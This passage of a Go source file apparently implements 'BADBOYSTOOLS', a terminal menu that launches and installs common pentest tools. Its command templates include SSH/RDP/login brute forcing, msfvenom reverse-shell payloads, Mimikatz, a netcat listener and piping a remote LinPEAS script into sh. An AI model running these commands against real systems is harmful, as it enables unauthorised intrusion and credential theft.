// =========================================================
//  BADBOYSTOOLS v3.0 - Go + Bubble Tea Edition
//  Premium Hacker Tools TUI
//
//  Upgrade v3.0 (Major Overhaul):
//  ��� Professional 3-panel UI with modern theme system
//  ✅ Smart cross-platform installer (apt/dnf/pacman/brew/snap/choco/scoop/winget)
//  ✅ Post-install verification & progress feedback
//  ✅ Responsive layout with terminal size breakpoints
//  ✅ Badge system for tool status visualization
//  ✅ Enhanced shell escaping & batch mode
//  ✅ Context-aware process cancellation (Ctrl+C)
//  ✅ Gradient-style status bars
//  ✅ Card-style detail panels
// =========================================================

package main

import (
	"bufio"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strings"
	"time"

	tea "github.com/charmbracelet/bubbletea"
	"github.com/charmbracelet/lipgloss"
)

// ==================================================
// THEME SYSTEM - Professional Dark Theme
// ==================================================

// Theme holds all color definitions for the application.
type Theme struct {
	// Base colors
	Bg        lipgloss.Color
	Surface   lipgloss.Color
	Surface2  lipgloss.Color
	Overlay   lipgloss.Color
	Border    lipgloss.Color
	BorderDim lipgloss.Color

	// Text colors
	Text     lipgloss.Color
	TextDim  lipgloss.Color
	TextMute lipgloss.Color
	White    lipgloss.Color

	// Accent colors
	Primary   lipgloss.Color
	Secondary lipgloss.Color
	Success   lipgloss.Color
	Warning   lipgloss.Color
	Error     lipgloss.Color
	Info      lipgloss.Color

	// Category-specific
	Cyan    lipgloss.Color
	Magenta lipgloss.Color
	Orange  lipgloss.Color
	Pink    lipgloss.Color
}

var theme = Theme{
	Bg:        lipgloss.Color("#0d1117"),
	Surface:   lipgloss.Color("#161b22"),
	Surface2:  lipgloss.Color("#1c2128"),
	Overlay:   lipgloss.Color("#21262d"),
	Border:    lipgloss.Color("#30363d"),
	BorderDim: lipgloss.Color("#21262d"),

	Text:     lipgloss.Color("#c9d1d9"),
	TextDim:  lipgloss.Color("#6e7681"),
	TextMute: lipgloss.Color("#484f58"),
	White:    lipgloss.Color("#f0f6fc"),

	Primary:   lipgloss.Color("#58a6ff"),
	Secondary: lipgloss.Color("#79c0ff"),
	Success:   lipgloss.Color("#3fb950"),
	Warning:   lipgloss.Color("#d29922"),
	Error:     lipgloss.Color("#f85149"),
	Info:      lipgloss.Color("#39d2e0"),

	Cyan:    lipgloss.Color("#39d2e0"),
	Magenta: lipgloss.Color("#bc8cff"),
	Orange:  lipgloss.Color("#f0883e"),
	Pink:    lipgloss.Color("#f778ba"),
}

// ==================================================
// STYLES - Derived from Theme
// ==================================================
var (
	// Text styles
	textStyle    = lipgloss.NewStyle().Foreground(theme.Text)
	dimStyle     = lipgloss.NewStyle().Foreground(theme.TextDim)
	muteStyle    = lipgloss.NewStyle().Foreground(theme.TextMute)
	whiteStyle   = lipgloss.NewStyle().Foreground(theme.White)
	boldStyle    = lipgloss.NewStyle().Foreground(theme.White).Bold(true)
	accentStyle  = lipgloss.NewStyle().Foreground(theme.Primary).Bold(true)
	greenStyle   = lipgloss.NewStyle().Foreground(theme.Success)
	redStyle     = lipgloss.NewStyle().Foreground(theme.Error)
	yellowStyle  = lipgloss.NewStyle().Foreground(theme.Warning)
	cyanStyle    = lipgloss.NewStyle().Foreground(theme.Cyan)
	magentaStyle = lipgloss.NewStyle().Foreground(theme.Magenta)
	orangeStyle  = lipgloss.NewStyle().Foreground(theme.Orange)

	// Logo
	logoStyle    = lipgloss.NewStyle().Foreground(theme.Error).Bold(true)
	logoSubStyle = lipgloss.NewStyle().Foreground(theme.Info).Bold(true)

	// Panel styles
	panelStyle = lipgloss.NewStyle().
			Border(lipgloss.RoundedBorder()).
			BorderForeground(theme.Border).
			Padding(1, 1)

	panelActiveStyle = lipgloss.NewStyle().
				Border(lipgloss.RoundedBorder()).
				BorderForeground(theme.Primary).
				Padding(1, 1)

	panelTitleStyle = lipgloss.NewStyle().
			Foreground(theme.White).
			Bold(true).
			MarginBottom(1)

	// Sidebar
	sidebarStyle = lipgloss.NewStyle().
			Border(lipgloss.RoundedBorder()).
			BorderForeground(theme.Border).
			Padding(1, 1).
			Width(32)

	sidebarTitleStyle = lipgloss.NewStyle().
				Bold(true).
				Foreground(theme.Primary).
				Padding(0, 1).
				MarginBottom(1)

	// Content
	contentStyle = lipgloss.NewStyle().
			Border(lipgloss.RoundedBorder()).
			BorderForeground(theme.Border).
			Padding(1, 2)

	// Category items
	selectedCatStyle = lipgloss.NewStyle().
				Bold(true).
				Foreground(theme.Bg).
				Background(theme.Primary).
				Padding(0, 1).
				Width(28)

	normalCatStyle = lipgloss.NewStyle().
			Foreground(theme.Text).
			Padding(0, 1).
			Width(28)

	hoveredCatStyle = lipgloss.NewStyle().
			Foreground(theme.White).
			Background(theme.Overlay).
			Padding(0, 1).
			Width(28)

	// Tool items
	toolSelectedStyle = lipgloss.NewStyle().
				Bold(true).
				Foreground(theme.Success).
				Padding(0, 1)

	toolNormalStyle = lipgloss.NewStyle().
			Foreground(theme.Text).
			Padding(0, 1)

	// Input
	inputStyle = lipgloss.NewStyle().
			Border(lipgloss.RoundedBorder()).
			BorderForeground(theme.Primary).
			Padding(0, 1).
			Width(60)

	// Output
	outputStyle = lipgloss.NewStyle().
			Border(lipgloss.RoundedBorder()).
			BorderForeground(theme.TextMute).
			Padding(0, 1)

	// Detail
	detailStyle = lipgloss.NewStyle().
			Border(lipgloss.NormalBorder()).
			BorderForeground(theme.Border).
			Padding(0, 1)

	// Badges
	badgeStyle = lipgloss.NewStyle().
			Foreground(theme.Bg).
			Background(theme.Primary).
			Padding(0, 1)

	badgeSuccessStyle = lipgloss.NewStyle().
				Foreground(theme.Bg).
				Background(theme.Success).
				Padding(0, 1)

	badgeErrorStyle = lipgloss.NewStyle().
			Foreground(theme.Bg).
			Background(theme.Error).
			Padding(0, 1)

	badgeWarnStyle = lipgloss.NewStyle().
			Foreground(theme.Bg).
			Background(theme.Warning).
			Padding(0, 1)

	badgeDimStyle = lipgloss.NewStyle().
			Foreground(theme.TextDim).
			Border(lipgloss.RoundedBorder()).
			BorderForeground(theme.Border).
			Padding(0, 1)

	// Bars
	topBarStyle = lipgloss.NewStyle().
			Background(theme.Surface).
			Foreground(theme.Text).
			Padding(0, 1)

	topBarBrandStyle = lipgloss.NewStyle().
				Foreground(theme.Primary).
				Bold(true)

	statusBarStyle = lipgloss.NewStyle().
			Background(theme.Surface).
			Foreground(theme.Text).
			Padding(0, 1)

	// Notice boxes
	errorBoxStyle = lipgloss.NewStyle().
			Border(lipgloss.RoundedBorder()).
			BorderForeground(theme.Error).
			Foreground(theme.Error).
			Padding(0, 2).
			Width(50)

	successBoxStyle = lipgloss.NewStyle().
			Border(lipgloss.RoundedBorder()).
			BorderForeground(theme.Success).
			Foreground(theme.Success).
			Padding(0, 2).
			Width(50)

	// Help
	helpStyle = lipgloss.NewStyle().Foreground(theme.TextDim).MarginTop(1)

	// Dividers
	dividerStyle = lipgloss.NewStyle().Foreground(theme.Border)
)

// Config represents user preferences and saved data.
type Config struct {
	Favorites    []string `json:"favorites"`     // Saved target domains/IPs
	WordlistPath string   `json:"wordlist_path"` // Global wordlist path
	LastTarget   string   `json:"last_target"`   // Last used target
	ShodanKey    string   `json:"shodan_key"`    // Shodan API Key
}

// loadConfig reads the config file from disk.
func loadConfig() Config {
	var cfg Config
	data, err := os.ReadFile("config.json")
	if err != nil {
		return Config{Favorites: []string{}}
	}
	_ = json.Unmarshal(data, &cfg)
	return cfg
}

// saveConfig writes the current config to disk.
func (c Config) save() {
	data, _ := json.MarshalIndent(c, "", "  ")
	_ = os.WriteFile("config.json", data, 0644)
}

// Tool represents a single security tool definition.
type Tool struct {
	Name     string // Display name of the tool
	Cmd      string // Binary name to check for availability
	Template string // Command template with placeholders (e.g., %s)
	Desc     string // Short description of what the tool does
	Input    string // Type of input required (domain, ip, etc.)
	Install  string // Base installation command (usually apt-based)
}

// Category represents a group of related tools.
type Category struct {
	Name  string         // Name of the category (e.g., Reconnaissance)
	Icon  string         // Emoji icon for display
	Color lipgloss.Style // Color style for the category
	Tools []Tool         // List of tools in this category
}

var categories = []Category{
	{
		Name: "Reconnaissance", Icon: "🔍", Color: cyanStyle,
		Tools: []Tool{
			{"Whois Lookup", "whois", "whois %s", "Domain information gathering", "domain", "apt install whois"},
			{"Nslookup", "nslookup", "nslookup %s", "DNS resolution query", "domain", "apt install dnsutils"},
			{"Subfinder", "subfinder", "subfinder -d %s -silent", "Subdomain discovery", "domain", "go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"},
			{"Amass", "amass", "amass enum -passive -d %s", "Attack surface mapping", "domain", "go install github.com/owasp-amass/amass/v4/cmd/amass@latest"},
			{"Httpx", "httpx", "echo %s | httpx -silent -status-code -title", "HTTP probe & status", "domain", "go install github.com/projectdiscovery/httpx/cmd/httpx@latest"},
			{"theHarvester", "theHarvester", "theHarvester -d %s -b google", "Email & domain OSINT", "domain", "custom install theharvester"},
			{"Waybackurls", "waybackurls", "echo %s | waybackurls", "Archive URL fetcher", "domain", "go install github.com/tomnomnom/waybackurls@latest"},
			{"Shodan Search", "shodan", "shodan search %s", "Search via Shodan CLI", "query", "pip install shodan"},
			{"Shodan Host", "shodan", "shodan host %s", "Get Shodan info for IP", "ip", "pip install shodan"},
		},
	},
	{
		Name: "Scanning", Icon: "📡", Color: yellowStyle,
		Tools: []Tool{
			{"Nmap Quick", "nmap", "nmap -sV --top-ports 100 %s", "Quick port & service scan", "ip", "apt install nmap"},
			{"Nmap Full", "nmap", "nmap -p- -sV -sC %s", "Full port scan + scripts", "ip", "apt install nmap"},
			{"Nmap Stealth", "nmap", "nmap -sS -T2 %s", "SYN stealth scan", "ip", "apt install nmap"},
			{"Nmap Vuln", "nmap", "nmap --script vuln %s", "Vulnerability NSE scripts", "ip", "apt install nmap"},
			{"Masscan", "masscan", "masscan %s -p1-65535 --rate=1000", "Mass IP port scanner", "ip_range", "apt install masscan"},
			{"Nikto", "nikto", "nikto -h %s", "Web server scanner", "url", "apt install nikto"},
			{"Dirsearch", "dirsearch", "dirsearch -u %s -e php,html,js", "Directory bruteforce", "url", "pip install dirsearch"},
			{"Gobuster", "gobuster", "gobuster dir -u %s -w wordlist.txt", "Dir/DNS buster", "url", "go install github.com/OJ/gobuster/v3@latest"},
			{"FFuF", "ffuf", "ffuf -u %s/FUZZ -w wordlist.txt", "Web fuzzer", "url", "go install github.com/ffuf/ffuf/v2@latest"},
		},
	},
	{
		Name: "Vulnerability", Icon: "🛡️", Color: magentaStyle,
		Tools: []Tool{
			{"Nuclei Auto", "nuclei", "nuclei -u %s -as", "Template-based vuln scanner", "url", "go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"},
			{"Nuclei Critical", "nuclei", "nuclei -u %s -severity critical", "Critical vulns only", "url", "go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"},
			{"SQLMap", "sqlmap", "sqlmap -u \"%s\" --batch --dbs", "SQL injection automation", "url", "pip install sqlmap"},
			{"Hydra SSH", "hydra", "hydra -l admin -P rockyou.txt %s ssh", "SSH brute force", "ip", "apt install hydra"},
			{"Hydra FTP", "hydra", "hydra -l admin -P rockyou.txt %s ftp", "FTP brute force", "ip", "apt install hydra"},
			{"Hydra RDP", "hydra", "hydra -l administrator -P rockyou.txt %s rdp", "RDP brute force", "ip", "apt install hydra"},
			{"Hydra HTTP POST", "hydra", "hydra -l admin -P rockyou.txt %s http-post-form '/login:user=^USER^&pass=^PASS^:F=incorrect'", "Web login brute force", "ip", "apt install hydra"},
			{"Hydra MySQL", "hydra", "hydra -l root -P rockyou.txt %s mysql", "MySQL brute force", "ip", "apt install hydra"},
			{"XSStrike", "xsstrike", "xsstrike -u \"%s\"", "XSS vulnerability scanner", "url", "pip install xsstrike"},
			{"Commix", "commix", "commix -u \"%s\"", "Command injection tester", "url", "pip install commix"},
		},
	},
	{
		Name: "Exploitation", Icon: "💀", Color: redStyle,
		Tools: []Tool{
			{"Metasploit", "msfconsole", "msfconsole", "Exploitation framework", "none", "custom install metasploit"},
			{"Msfvenom Win", "msfvenom", "msfvenom -p windows/meterpreter/reverse_tcp LHOST=%s LPORT=4444 -f exe -o shell.exe", "Windows payload", "ip", "custom install metasploit"},
			{"Msfvenom Linux", "msfvenom", "msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=%s LPORT=4444 -f elf -o shell.elf", "Linux payload", "ip", "custom install metasploit"},
			{"SearchSploit", "searchsploit", "searchsploit %s", "Exploit DB local search", "query", "apt install exploitdb"},
			{"Netcat Listen", "nc", "nc -lvnp %s", "Listen for connections", "port", "apt install netcat"},
		},
	},
	{
		Name: "Wireless", Icon: "📶", Color: accentStyle,
		Tools: []Tool{
			{"Aircrack-ng", "aircrack-ng", "aircrack-ng %s", "WiFi security auditing", "file", "apt install aircrack-ng"},
			{"Tshark", "tshark", "tshark -i %s -c 100", "Terminal packet capture", "interface", "apt install tshark"},
			{"Arp-scan", "arp-scan", "arp-scan --localnet", "LAN device discovery", "none", "apt install arp-scan"},
			{"Bettercap", "bettercap", "bettercap", "MITM attack framework", "none", "apt install bettercap"},
			{"Tcpdump", "tcpdump", "tcpdump -i %s -c 50 -v", "Raw packet capture", "interface", "apt install tcpdump"},
		},
	},
	{
		Name: "Post Exploit", Icon: "🏴", Color: greenStyle,
		Tools: []Tool{
			{"LinPEAS", "curl", "curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh", "Linux privilege escalation", "none", "none"},
			{"Mimikatz", "mimikatz", "mimikatz.exe", "Windows credential dump", "none", "none"},
			{"Chisel", "chisel", "chisel server -p %s --reverse", "TCP/UDP tunneling", "port", "go install github.com/jpillora/chisel@latest"},
			{"Ligolo-ng", "ligolo-proxy", "ligolo-proxy -selfcert", "Pivoting proxy", "none", "go install github.com/nicocha30/ligolo-ng@latest"},
		},
	},
	{
		Name: "OSINT", Icon: "🕵️", Color: yellowStyle,
		Tools: []Tool{
			{"Sherlock", "sherlock", "sherlock %s", "Username across platforms", "username", "pip install sherlock-project"},
			{"Holehe", "holehe", "holehe %s", "Email account checker", "email", "pip install holehe"},
			{"PhoneInfoga", "phoneinfoga", "phoneinfoga scan -n %s", "Phone number OSINT", "phone", "go install github.com/sundowndev/phoneinfoga/v2@latest"},
			{"ExifTool", "exiftool", "exiftool %s", "File metadata extractor", "file", "apt install libimage-exiftool-perl"},
		},
	},
	{
		Name: "Password Crack", Icon: "🔑", Color: orangeStyle,
		Tools: []Tool{
			{"John the Ripper", "john", "john --wordlist=rockyou.txt %s", "Password hash cracker", "file", "apt install john"},
			{"Hashcat MD5", "hashcat", "hashcat -m 0 %s rockyou.txt", "GPU MD5 hash crack", "file", "apt install hashcat"},
			{"Hashcat SHA256", "hashcat", "hashcat -m 1400 %s rockyou.txt", "GPU SHA256 hash crack", "file", "apt install hashcat"},
			{"Hashid", "hashid", "hashid %s", "Hash type identifier", "hash", "pip install hashid"},
			{"Hash-identifier", "hash-identifier", "hash-identifier", "Interactive hash ID", "none", "apt install hash-identifier"},
			{"Medusa", "medusa", "medusa -h %s -u admin -P rockyou.txt -M ssh", "Multi-protocol brute force", "ip", "apt install medusa"},
		},
	},
	{
		Name: "Utility", Icon: "🛠️", Color: lipgloss.NewStyle().Foreground(theme.Text),
		Tools: []Tool{
			{"CeWL", "cewl", "cewl %s -d 2 -m 5 -w wordlist.txt", "Wordlist from website", "url", "apt install cewl"},
			{"Crunch", "crunch", "crunch 6 8 abcdefghijklmnopqrstuvwxyz0123456789 -o wordlist.txt", "Custom wordlist generator", "none", "apt install crunch"},
			{"Ngrok TCP", "ngrok", "ngrok tcp %s", "Port forwarding tunnel", "port", "none"},
			{"Wget Mirror", "wget", "wget --mirror -p --convert-links %s", "Website cloner/mirror", "url", "apt install wget"},
		},
	},
	{
		Name: "Archive", Icon: "📂", Color: whiteStyle,
		Tools: []Tool{
			{"View Logs", "logs", "", "Manage and view scan results", "none", ""},
			{"Clean All Logs", "clear", "", "Delete all log files in logs directory", "none", ""},
		},
	},
	{
		Name: "Settings", Icon: "⚙️", Color: dimStyle,
		Tools: []Tool{
			{"User Config", "config", "", "Manage favorites and paths", "none", ""},
			{"Shodan Init", "shodan_init", "shodan init %s", "Initialize Shodan API Key", "api_key", "pip install shodan"},
			{"Auto Install All", "install_all_badboys", "", "Auto-install ALL missing tools", "none", ""},
		},
	},
}

var inputHints = map[string]string{
	"domain":    "example.com",
	"ip":        "192.168.1.1",
	"ip_range":  "192.168.1.0/24",
	"url":       "https://target.com",
	"query":     "apache 2.4",
	"port":      "4444",
	"file":      "/path/to/file",
	"interface": "eth0",
	"username":  "johndoe",
	"email":     "target@email.com",
	"phone":     "+628123456789",
	"hash":      "5f4dcc3b5aa765d61d8327deb882cf99",
	"api_key":   "SHODAN_API_KEY_HERE",
	"none":      "",
}

// ==================================================
// INPUT VALIDATION
// ==================================================
var (
	domainRegex = regexp.MustCompile(`^[a-zA-Z0-9]([a-zA-Z0-9-]*[a-zA-Z0-9])?(\.[a-zA-Z]{2,})+$`)
	portRegex   = regexp.MustCompile(`^\d{1,5}$`)
	emailRegex  = regexp.MustCompile(`^[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}$`)
	phoneRegex  = regexp.MustCompile(`^\+?\d{8,15}$`)
)

// normalizeAndValidateInput validates user input against the required input type.
func normalizeAndValidateInput(inputType, value string) (string, bool, string) {
	value = strings.TrimSpace(value)
	if value == "" {
		return "", false, "Input tidak boleh kosong"
	}

	switch inputType {
	case "domain":
		if !domainRegex.MatchString(value) {
			return "", false, "Format domain salah (contoh: example.com)"
		}
		return value, true, ""

	case "ip":
		if ip := net.ParseIP(value); ip == nil {
			return "", false, "Format IP salah (contoh: 192.168.1.1)"
		}
		return value, true, ""

	case "ip_range":
		if strings.Contains(value, "/") {
			if _, _, err := net.ParseCIDR(value); err != nil {
				return "", false, "Format CIDR salah (contoh: 192.168.1.0/24)"
			}
			return value, true, ""
		}
		if ip := net.ParseIP(value); ip == nil {
			return "", false, "Format IP salah (contoh: 192.168.1.1)"
		}
		return value, true, ""

	case "url":
		if !strings.HasPrefix(value, "http://") && !strings.HasPrefix(value, "https://") {
			value = "https://" + value
		}
		u, err := url.Parse(value)
		if err != nil || u == nil {
			return "", false, "Format URL salah (contoh: https://target.com)"
		}
		if u.Scheme != "http" && u.Scheme != "https" {
			return "", false, "URL harus memakai http/https"
		}
		if u.Host == "" {
			return "", false, "URL harus memiliki host (contoh: https://target.com)"
		}
		return value, true, ""

	case "port":
		if !portRegex.MatchString(value) {
			return "", false, "Port harus angka 1-65535"
		}
		p := 0
		for _, ch := range value {
			p = p*10 + int(ch-'0')
			if p > 65535 {
				break
			}
		}
		if p < 1 || p > 65535 {
			return "", false, "Port harus di range 1-65535"
		}
		return value, true, ""

	case "email":
		if !emailRegex.MatchString(value) {
			return "", false, "Format email salah (contoh: user@domain.com)"
		}
		return value, true, ""

	case "phone":
		if !phoneRegex.MatchString(value) {
			return "", false, "Format telepon salah (contoh: +628123456789)"
		}
		return value, true, ""

	case "query", "username", "hash", "file", "interface", "command", "api_key":
		return value, true, ""

	case "none":
		return "", true, ""
	}

	return value, true, ""
}

// escapeShellArg escapes a string to be safely used as a single shell argument.
func escapeShellArg(arg string) string {
	if runtime.GOOS == "windows" {
		return `"` + strings.ReplaceAll(arg, `"`, `""`) + `"`
	}
	return "'" + strings.ReplaceAll(arg, "'", `'\''`) + "'"
}

// dropLastRune safely removes the last character from a string.
func dropLastRune(s string) string {
	r := []rune(s)
	if len(r) == 0 {
		return s
	}
	return string(r[:len(r)-1])
}

// ==================================================
// SMART INSTALLER SYSTEM v2.0
// ==================================================

// PackageManager represents a detected system package manager.
type PackageManager struct {
	Name       string // Display name
	Cmd        string // Binary name
	InstallFmt string // Format string for install command (use %s for package)
	UpdateCmd  string // Command to update package list
	NeedsSudo  bool   // Whether sudo is required
}

// detectPackageManager returns the best available package manager for the current OS.
func detectPackageManager() PackageManager {
	if runtime.GOOS == "windows" {
		managers := []PackageManager{
			{"winget", "winget", "winget install -e --id %s", "", false},
			{"Chocolatey", "choco", "choco install %s -y", "", false},
			{"Scoop", "scoop", "scoop install %s", "", false},
		}
		for _, m := range managers {
			if _, err := exec.LookPath(m.Cmd); err == nil {
				return m
			}
		}
		return PackageManager{Name: "none"}
	}

	if runtime.GOOS == "darwin" {
		if _, err := exec.LookPath("brew"); err == nil {
			return PackageManager{"Homebrew", "brew", "brew install %s", "brew update", false}
		}
		return PackageManager{Name: "none"}
	}

	// Linux package managers in priority order
	managers := []PackageManager{
		{"apt", "apt-get", "sudo apt-get install -y %s", "sudo apt-get update", true},
		{"dnf", "dnf", "sudo dnf install -y %s", "", true},
		{"yum", "yum", "sudo yum install -y %s", "", true},
		{"pacman", "pacman", "sudo pacman -S --noconfirm %s", "sudo pacman -Sy", true},
		{"zypper", "zypper", "sudo zypper install -y %s", "sudo zypper refresh", true},
		{"apk", "apk", "sudo apk add %s", "sudo apk update", true},
		{"snap", "snap", "sudo snap install %s", "", true},
	}

	for _, m := range managers {
		if _, err := exec.LookPath(m.Cmd); err == nil {
			return m
		}
	}
	return PackageManager{Name: "none"}
}

// packageNameMap translates apt package names to other package managers.
var packageNameMap = map[string]map[string]string{
	"dnsutils": {
		"Chocolatey": "bind-toolsonly",
		"Scoop":      "bind",
		"winget":     "ISC.BIND",
		"Homebrew":   "bind",
		"dnf":        "bind-utils",
		"yum":        "bind-utils",
		"pacman":     "bind",
		"apk":        "bind-tools",
	},
	"libimage-exiftool-perl": {
		"Chocolatey": "exiftool",
		"Scoop":      "exiftool",
		"winget":     "OliverBetz.ExifTool",
		"Homebrew":   "exiftool",
		"dnf":        "perl-Image-ExifTool",
		"yum":        "perl-Image-ExifTool",
		"pacman":     "perl-image-exiftool",
		"apk":        "exiftool",
	},
	"netcat": {
		"pacman":   "openbsd-netcat",
		"Homebrew": "netcat",
		"dnf":      "nmap-ncat",
		"yum":      "nmap-ncat",
	},
	"exploitdb": {
		"Homebrew": "exploitdb",
		"pacman":   "exploitdb",
	},
	"hash-identifier": {
		"Chocolatey": "",
		"Scoop":      "",
		"winget":     "",
	},
}

// translatePackageName converts an apt package name to the equivalent for a given package manager.
func translatePackageName(aptPkg string, pmName string) string {
	if mapping, ok := packageNameMap[aptPkg]; ok {
		if translated, ok := mapping[pmName]; ok {
			return translated
		}
	}
	return aptPkg
}

// buildInstallCommand constructs the full installation command with optional update and verification.
func buildInstallCommand(tool Tool, pm PackageManager, pkg string) string {
	var parts []string

	// Pre-install message
	parts = append(parts, fmt.Sprintf(`echo "📦 Installing %s via %s..."`, tool.Name, pm.Name))

	// Update package list if available
	if pm.UpdateCmd != "" {
		parts = append(parts, fmt.Sprintf(`echo "🔄 Updating package list..." && %s`, pm.UpdateCmd))
	}

	// Install command
	installCmd := fmt.Sprintf(pm.InstallFmt, pkg)
	parts = append(parts, installCmd)

	// Post-install verification
	parts = append(parts, fmt.Sprintf(`if command -v %s >/dev/null 2>&1; then echo "✅ %s installed successfully!"; else echo "⚠️  %s may not be in PATH. Check installation manually."; fi`, tool.Cmd, tool.Name, tool.Name))

	return strings.Join(parts, " && ")
}

// buildWindowsInstallCommand constructs the installation command for Windows with fallback support.
func buildWindowsInstallCommand(tool Tool, pkg string) string {
	return fmt.Sprintf(
		`powershell -NoProfile -Command "`+
			`$ErrorActionPreference = 'SilentlyContinue'; `+
			`Write-Host '📦 Installing %s...' -ForegroundColor Cyan; `+
			`$winget = Get-Command winget -ErrorAction SilentlyContinue; `+
			`$choco = Get-Command choco -ErrorAction SilentlyContinue; `+
			`$scoop = Get-Command scoop -ErrorAction SilentlyContinue; `+
			`if ($winget) { `+
			`Write-Host '  Using winget...' -ForegroundColor Yellow; `+
			`winget install -e --id %s --accept-source-agreements --accept-package-agreements `+
			`} elseif ($choco) { `+
			`Write-Host '  Using Chocolatey...' -ForegroundColor Yellow; `+
			`choco install %s -y `+
			`} elseif ($scoop) { `+
			`Write-Host '  Using Scoop...' -ForegroundColor Yellow; `+
			`scoop install %s `+
			`} else { `+
			`Write-Host '❌ No package manager found!' -ForegroundColor Red; `+
			`Write-Host '💡 Install one of:' -ForegroundColor Yellow; `+
			`Write-Host '   winget : Built into Windows 10/11' -ForegroundColor Gray; `+
			`Write-Host '   choco  : https://chocolatey.org/install' -ForegroundColor Gray; `+
			`Write-Host '   scoop  : https://scoop.sh/' -ForegroundColor Gray; `+
			`exit 1 `+
			`}; `+
			`if (Get-Command %s -ErrorAction SilentlyContinue) { `+
			`Write-Host '✅ %s installed successfully!' -ForegroundColor Green `+
			`} else { `+
			`Write-Host '⚠️  %s may need a terminal restart to be found in PATH.' -ForegroundColor Yellow `+
			`}"`,
		tool.Name, pkg, pkg, pkg, tool.Cmd, tool.Name, tool.Name,
	)
}

// getSmartInstallCmd returns the appropriate installation command based on OS and available package managers.
func getSmartInstallCmd(tool Tool) string {
	if tool.Install == "" || tool.Install == "none" {
		return ""
	}

	// ── Custom installers ──────────────────────────────────
	if tool.Install == "custom install metasploit" {
		return getMetasploitInstallCmd()
	}

	if tool.Install == "custom install theharvester" {
		return getTheHarvesterInstallCmd()
	}

	// ── Go-based tools ─────────────────────────────────────
	if strings.HasPrefix(tool.Install, "go install") {
		return buildGoInstallCmd(tool.Install)
	}

	// ── pip-based tools ────────────────────────────────────
	if strings.HasPrefix(tool.Install, "pip install") {
		return buildPipInstallCmd(tool)
	}

	// ── apt-based tools (translate to local PM) ────────────
	if strings.HasPrefix(tool.Install, "apt install") {
		aptPkg := strings.TrimPrefix(tool.Install, "apt install ")
		aptPkg = strings.TrimSpace(aptPkg)

		if runtime.GOOS == "windows" {
			winPkg := translatePackageName(aptPkg, "winget")
			if winPkg == "" {
				return ""
			}
			return buildWindowsInstallCommand(tool, winPkg)
		}

		pm := detectPackageManager()
		if pm.Name == "none" {
			return fmt.Sprintf(`echo "❌ No supported package manager found. Please install %s manually."`, aptPkg)
		}

		pkg := translatePackageName(aptPkg, pm.Name)
		if pkg == "" {
			return fmt.Sprintf(`echo "❌ Package %s is not available for %s. Please install manually."`, aptPkg, pm.Name)
		}

		return buildInstallCommand(tool, pm, pkg)
	}

	// ── Pipe-based installers (curl | sh) ──────────────────
	if strings.Contains(tool.Install, "| sh") || strings.Contains(tool.Install, "| bash") {
		if runtime.GOOS == "windows" {
			return ""
		}
		return fmt.Sprintf(`echo "📦 Running installer for %s..." && %s && echo "✅ Done!"`, tool.Name, tool.Install)
	}

	return tool.Install
}

// getMetasploitInstallCmd returns the installation command for Metasploit based on OS.
func getMetasploitInstallCmd() string {
	if runtime.GOOS == "windows" {
		return `powershell -NoProfile -Command "` +
			`Write-Host '📦 Installing Metasploit Framework...' -ForegroundColor Cyan; ` +
			`Write-Host '💡 Download from: https://www.metasploit.com/download' -ForegroundColor Yellow; ` +
			`Write-Host '   Or use: choco install metasploit -y' -ForegroundColor Gray; ` +
			`$choco = Get-Command choco -ErrorAction SilentlyContinue; ` +
			`if ($choco) { choco install metasploit -y } ` +
			`else { Start-Process 'https://www.metasploit.com/download' }"`
	}

	if runtime.GOOS == "darwin" {
		return `echo "📦 Installing Metasploit via Homebrew..." && ` +
			`brew install metasploit && ` +
			`echo "✅ Metasploit installed! Run 'msfconsole' to start."`
	}

	// Linux: try snap first, then curl installer
	return `echo "📦 Installing Metasploit Framework..." && ` +
		`if command -v snap >/dev/null 2>&1; then ` +
		`echo "  Using Snap (recommended)..." && ` +
		`sudo snap install metasploit-framework && ` +
		`sudo ln -sf /snap/bin/metasploit-framework.msfconsole /usr/local/bin/msfconsole 2>/dev/null && ` +
		`sudo ln -sf /snap/bin/metasploit-framework.msfvenom /usr/local/bin/msfvenom 2>/dev/null; ` +
		`elif command -v curl >/dev/null 2>&1; then ` +
		`echo "  Using official installer..." && ` +
		`curl https://raw.githubusercontent.com/rapid7/metasploit-framework/master/msfinstall | sudo bash; ` +
		`else ` +
		`echo "❌ Neither snap nor curl found. Install manually: https://docs.metasploit.com/"; ` +
		`exit 1; ` +
		`fi && ` +
		`if command -v msfconsole >/dev/null 2>&1; then ` +
		`echo "✅ Metasploit installed successfully!"; ` +
		`else ` +
		`echo "⚠️  Metasploit installed but may need PATH configuration."; ` +
		`fi`
}

// getTheHarvesterInstallCmd returns the installation command for theHarvester.
func getTheHarvesterInstallCmd() string {
	if runtime.GOOS == "windows" {
		return `powershell -NoProfile -Command "` +
			`Write-Host '📦 Installing theHarvester...' -ForegroundColor Cyan; ` +
			`pip install theHarvester; ` +
			`if (Get-Command theHarvester -ErrorAction SilentlyContinue) { ` +
			`Write-Host '✅ theHarvester installed!' -ForegroundColor Green ` +
			`} else { Write-Host '⚠️  Try: pip install theHarvester' -ForegroundColor Yellow }"`
	}

	return `echo "📦 Installing theHarvester..." && ` +
		`python_ver=$(python3 -c 'import sys; print(".".join(map(str, sys.version_info[:2])))' 2>/dev/null || echo "0.0") && ` +
		`echo "🔍 Detected Python $python_ver" && ` +
		`if python3 -m pip install theHarvester 2>/dev/null; then ` +
		`echo "✅ Installed via pip!"; ` +
		`elif python3 -m pip install theHarvester --break-system-packages 2>/dev/null; then ` +
		`echo "✅ Installed via pip (--break-system-packages)!"; ` +
		`else ` +
		`echo "📥 Falling back to git clone..." && ` +
		`cd /tmp && rm -rf theHarvester && ` +
		`git clone https://github.com/laramies/theHarvester.git && ` +
		`cd theHarvester && ` +
		`if [ -f "requirements.txt" ]; then ` +
		`python3 -m pip install -r requirements.txt --break-system-packages 2>/dev/null || python3 -m pip install -r requirements.txt; ` +
		`fi && ` +
